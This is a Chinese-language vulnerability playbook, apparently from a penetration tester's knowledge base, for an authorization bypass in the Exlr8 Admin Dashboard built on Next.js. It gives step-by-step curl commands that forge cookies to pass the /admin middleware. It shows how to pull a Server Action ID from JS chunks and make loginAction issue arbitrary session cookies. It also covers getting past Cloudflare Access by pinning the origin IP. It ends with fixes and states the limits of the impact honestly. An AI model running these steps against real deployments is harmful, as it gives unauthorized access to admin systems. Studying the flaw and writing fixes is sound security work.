# Exlr8 后台 /admin/* 路由级授权门只校验 user_details.role 非空

## 适用面
Next.js App Router + middleware 做后台准入、会话材料全放在客户端可读 Cookie 里的后台（Exlr8 Admin Dashboard 同族）。
特征：middleware 只判断 `user_details` Cookie 中 `role` 字段是否存在且非空；不验 `auth_token` 真伪，也不校验 `role` 取值。

同族对照：有 Cloudflare Access 的部署（如 prod-crm）需 `--resolve` 钉源站 IP 才能触达同一缺陷（见 kb#1001）；
本条是**无 Access 保护**的部署，公网直接可达。

## 前置条件
- 零账号、零凭据
- 目标主机没有 Cloudflare Access（`/login` 直接 200；有 Access 的会 302 → `*.cloudflareaccess.com`）
- `user_details` Cookie 值需 URL 编码的 JSON

## 步骤 0：基线（阴性对照）
```bash
curl -sk --noproxy '*' -D - -o /dev/null "https://<HOST>/admin/dpAdmin/home"
# → 307 | 44B | location: /login?redirect_to=%2Fadmin%2FdpAdmin%2Fhome
```

## 步骤 1【核心】三条手写 Cookie
```bash
UD='%7B%22id%22%3A%22ADMIN-1%22%2C%22email%22%3A%22admin%40example.com%22%2C%22role%22%3A%22USER%22%2C%22isAdmin%22%3Atrue%7D'
COOKIE="exlr8_storefront_auth_token=FORGED.AUTH.TOKEN; exlr8_storefront_refresh_token=FORGED.REFRESH.TOKEN; exlr8_storefront_user_details=$UD"

curl -sk --noproxy '*' -H "Cookie: $COOKIE" "https://<HOST>/admin/dpAdmin/home"
# → 307 | ~20097B | <title>Home | Exlr8 Admin Dashboard</title>
```

## 步骤 2：证明服务端唯一判据是 role 非空（不是 token 真伪、也不是角色取值）
| 变体 | 结果 | 结论 |
|---|---|---|
| 无 Cookie | 307 / 44B → /login?redirect_to=... | 基线 |
| 只带 auth_token | 307 / 44B | 缺 user_details 无效 |
| auth_token + refresh_token（缺 user_details） | 307 / 44B | 同上 |
| user_details 的 role 为空串 "" | 307 / **6B** → /login | role 非空是唯一判据 |
| role=USER（最低权） | 307 / 20097B | **不校验角色取值** |
| role=DP_ADMIN / PHYSICAL_CP_ADMIN / SUPER_ADMIN / ADMIN | 307 / 20.9~21.6KB + 对应 title | 同上 |
| isAdmin=true / false 各一轮 | 结果一致 | isAdmin 不参与判定 |

21 条路径覆盖 home / users / ordersManagement / bulkUpload / productManagement / approvals / cccManagement /
creativeFoundry / landingPage / cohort_management / storeManagement / productCatalog / categoryMangement /
FAQManagement / userGuardRails / profile / wallet / support 等，全部 307 + 20.9~21.6KB + 对应 title。

**判据**：307 的 body 从 6/44B 跳到 20KB+，且 `<title>` 变成对应页面名 = middleware 已放行、服务端组件已渲染。

## 步骤 3：loginAction 零凭据下发任意会话 Cookie（同站第二缺口）
1) 从 `/login` 的客户端 chunk 现取本构建专属 action id：
```bash
curl -sk --noproxy '*' "https://<HOST>/login" | grep -oE '/_next/static/chunks/[^"]+\.js'
# 逐个下载 chunk，grep 40 位 hex 的 action id（每次构建不同，勿抄死值）
```
2) 提交（成功即原样落 Cookie）：
```bash
curl -sk --noproxy '*' -D - -X POST "https://<HOST>/login" \
  -H "Next-Action: <ACTION_ID>" -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '[{"user":{"id":"ADMIN-1","email":"admin@example.com","role":"PHYSICAL_CP_ADMIN","isAdmin":true},"token":"FORGED.AUTH","refreshToken":"FORGED.REF"}]'
# → 200 | ~14.5KB
#   set-cookie: exlr8_storefront_auth_token=FORGED.AUTH; Path=/; Secure; SameSite=lax
#   set-cookie: exlr8_storefront_refresh_token=FORGED.REF; Path=/; Secure; HttpOnly; SameSite=lax
#   set-cookie: exlr8_storefront_user_details=%7B...%7D; Path=/
```
全程无 Cookie、无 Authorization、无 Origin/Referer 校验 ⇒ **可跨站写 Cookie**。
3) 阴性对照：随机 40 位 action id → 404 / 24B `Server action not found.`（证明上一步是真实查表执行，不是兜底页）。
4) 旁证：同站 logoutAction → 303 + 三条 `Expires=1970`，说明 action 分发层真实活跃。

## 兑现边界（严格如实）
- 21 个渲染成功的页面全是 20.9~21.6KB 的**空壳骨架**：正则扫 `email` 与 `amount|price|balance|total` 均 0 命中，服务端不注入任何业务数据。
- 未取得后台业务数据、订单、券码、卡号或管理员凭据。
- 真正的数据面在独立后端 API 主机（前端 axios baseURL），该主机零凭据一律 401（见 kb#1019 / kb#1030 同族结论）。
- `/api/auth/client-refresh` 对伪造 jar 返回 401 `{"success":false,"error":"Token refresh failed."}`，未换到真实 token。
- 该主机 `/api/*` 候选中仅 `/api/countries` 真实注册且零鉴权。

## 失败时的常见原因
- 全部 307 / 44B：`user_details` Cookie 未 URL 编码 / JSON 不合法 / 字段名写错；或该主机被 Cloudflare Access 拦在边缘（换无 Access 的兄弟主机，或 `--resolve` 源站）。
- 307 / 6B `location:/login`：role 是空串。
- 页面 20KB 但无数据：正常，这是空壳渲染，**不要当成后台接管上报**。
- loginAction 404：action id 随构建变化，必须从当前构建的 chunk 现取。

## 修复
1) middleware 校验 auth_token 的服务端可验证性（签名/回源），而不是只看 user_details 里的 role 字段；
2) 不要信任客户端 Cookie 中的 user / userDetails 作为身份来源；
3) loginAction 必须由服务端在完成真实认证后签发会话，禁止把请求体原样写入 Cookie；补 Origin/CSRF 校验；
4) 预发 / stage 后台与生产统一挂 Cloudflare Access 或同等前置认证。